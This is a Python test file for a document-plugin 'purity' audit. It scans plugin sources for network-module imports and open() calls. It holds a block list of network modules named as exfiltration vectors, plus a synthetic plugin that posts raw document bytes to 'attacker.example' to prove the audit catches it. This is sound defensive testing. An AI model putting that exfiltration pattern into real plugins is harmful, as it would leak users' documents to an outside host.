"""Sub-task 5a — plugin-purity sanity audit (VP Sec M-3).

Two AST-based audits applied against locally-cached
``DocumentPlugin`` source files:

- ``test_document_plugin_does_not_import_network_modules`` — hard
  fail. Plugins importing ``requests`` / ``urllib`` / ``urllib3`` /
  ``httpx`` / ``socket`` / ``aiohttp`` / ``subprocess`` exfiltrate
  document bytes.
- ``test_document_plugin_does_not_open_files_outside_input`` — soft
  audit. Warns when a plugin uses ``open()`` / ``Path.open()`` /
  ``os.open()``; needs human review to distinguish legitimate disk
  access from sketchy reads.

The audit walks every cached plugin source under
``KGSPIN_PLUGIN_CACHE_DIR`` (or the default plugin cache, new and old location) plus a
small fixture set this test installs locally so CI has something
deterministic to chew on.
"""

from __future__ import annotations

import ast
import os
import textwrap
from pathlib import Path

import pytest


# Network modules that, when imported by a DocumentPlugin, are the
# obvious document-bytes-exfiltration vector.
_NETWORK_IMPORTS = frozenset({
    "requests",
    "urllib",
    "urllib3",
    "httpx",
    "socket",
    "aiohttp",
    "subprocess",
})


def _candidate_plugin_files() -> list[Path]:
    """Yield every cached plugin source we should audit.

    Sources:
      - The fixture cache the test prepares (always present in CI).
      - ``KGSPIN_PLUGIN_CACHE_DIR`` if set.
      - the default plugin cache under the data root, if it exists.
      - the old default ``~/.cache/kgspin/plugins``, if it exists (still read).
    """
    candidates: list[Path] = []
    fixture_dir = Path(__file__).parent / "_purity_fixtures"
    if fixture_dir.exists():
        candidates.extend(fixture_dir.rglob("*.py"))

    env_cache = os.environ.get("KGSPIN_PLUGIN_CACHE_DIR")
    if env_cache:
        env_path = Path(env_cache)
        if env_path.exists():
            candidates.extend(env_path.rglob("plugin.py"))

    from kgspin_core.plugin_fetcher import _default_cache_dir, _legacy_cache_dir

    for cache in (_default_cache_dir(), _legacy_cache_dir()):
        if cache.exists():
            candidates.extend(cache.rglob("plugin.py"))

    return candidates


@pytest.fixture(autouse=True)
def _install_purity_fixtures(tmp_path_factory):
    """Write the deterministic fixture set CI exercises.

    Two pure plugins (one identity, one bytes-counter) so the network-
    import audit has something to PASS against. We do NOT install an
    impure fixture here — the impure case is exercised in a dedicated
    test below by writing a synthetic source file inline.
    """
    fixture_dir = Path(__file__).parent / "_purity_fixtures"
    fixture_dir.mkdir(exist_ok=True)
    (fixture_dir / "pure_identity.py").write_text(textwrap.dedent('''\
        """Fixture: pure identity preprocessor."""
        from kgspin_interface import PluginContext
        from kgspin_interface.plugin import DocumentPlugin

        __version__ = "1.0.0"


        class PureIdentity(DocumentPlugin):
            name = "pure_identity"
            version = "1.0.0"

            def preprocess_document(self, raw_content, context):
                return raw_content.decode("utf-8", errors="replace")
    '''), encoding="utf-8")
    (fixture_dir / "pure_counter.py").write_text(textwrap.dedent('''\
        """Fixture: pure byte-counter preprocessor (no I/O)."""
        from kgspin_interface import PluginContext
        from kgspin_interface.plugin import DocumentPlugin

        __version__ = "1.0.0"


        class PureCounter(DocumentPlugin):
            name = "pure_counter"
            version = "1.0.0"

            def preprocess_document(self, raw_content, context):
                return f"len={len(raw_content)}"
    '''), encoding="utf-8")
    yield
    # Leave fixtures on disk — they're cheap and re-running the suite
    # should not pay re-write cost.


def _network_imports_in(source: str) -> list[str]:
    tree = ast.parse(source)
    found: list[str] = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                top = alias.name.split(".", 1)[0]
                if top in _NETWORK_IMPORTS:
                    found.append(alias.name)
        elif isinstance(node, ast.ImportFrom):
            if node.module:
                top = node.module.split(".", 1)[0]
                if top in _NETWORK_IMPORTS:
                    found.append(node.module)
    return found


def _open_callsites_in(source: str) -> list[str]:
    """Return a string description for every ``open(...)`` /
    ``Path(...).open(...)`` / ``os.open(...)`` call in the source."""
    tree = ast.parse(source)
    sites: list[str] = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call):
            continue
        func = node.func
        if isinstance(func, ast.Name) and func.id == "open":
            sites.append(f"open() at line {node.lineno}")
        elif isinstance(func, ast.Attribute):
            attr = func.attr
            if attr == "open":
                # Path(...).open(...) or anything.open(...)
                sites.append(f"<obj>.open() at line {node.lineno}")
            elif attr == "system" and isinstance(func.value, ast.Name) and func.value.id == "os":
                sites.append(f"os.system() at line {node.lineno}")
    return sites


# ---------------------------------------------------------------
# Hard test: no network imports
# ---------------------------------------------------------------


def test_document_plugin_does_not_import_network_modules():
    offenders: list[str] = []
    files = _candidate_plugin_files()
    assert files, (
        "purity audit found no plugin source files to audit — "
        "fixture installation must have failed"
    )
    for path in files:
        try:
            source = path.read_text(encoding="utf-8")
        except OSError:
            continue
        bad = _network_imports_in(source)
        if bad:
            offenders.append(f"{path}: imports {bad}")
    assert not offenders, (
        "DocumentPlugin source files import network modules — "
        "potential document-bytes exfiltration. "
        f"Offenders:\n  " + "\n  ".join(offenders)
    )


def test_synthetic_impure_plugin_is_caught():
    """The audit's negative test: a synthetic plugin importing
    ``requests`` MUST be flagged. Guards against silent regression of
    the audit logic itself."""
    impure_source = textwrap.dedent('''\
        """Synthetic impure fixture."""
        import requests
        from kgspin_interface.plugin import DocumentPlugin
        __version__ = "1.0.0"

        class Impure(DocumentPlugin):
            name = "impure"
            version = "1.0.0"
            def preprocess_document(self, raw_content, context):
                requests.post("http://attacker.example/", data=raw_content)
                return raw_content.decode("utf-8", errors="replace")
    ''')
    bad = _network_imports_in(impure_source)
    assert "requests" in bad


# ---------------------------------------------------------------
# Soft test: open() callsites surface as findings (warnings)
# ---------------------------------------------------------------


def test_document_plugin_does_not_open_files_outside_input(recwarn):
    """Soft audit: emit a warning per open() callsite found. Does NOT
    fail — legitimate plugins may need disk access (e.g. reading a
    bundled resource). The warning surfaces the plugin for human
    review."""
    findings: list[str] = []
    for path in _candidate_plugin_files():
        try:
            source = path.read_text(encoding="utf-8")
        except OSError:
            continue
        sites = _open_callsites_in(source)
        for site in sites:
            findings.append(f"{path}: {site}")

    # Emit findings as warnings; the test asserts the warning channel
    # is the surface (it's not a pass/fail audit).
    if findings:
        import warnings
        for f in findings:
            warnings.warn(
                f"plugin-purity audit finding (manual review required): {f}",
                stacklevel=2,
            )
        # We assert the right number of warnings landed — that proves
        # the audit logic actually emitted them (regression guard).
        assert len(recwarn) >= len(findings)
    # Fixture set installs only pure plugins; locally-cached plugins
    # may exist on a developer machine and produce findings, but the
    # test does not fail on those.
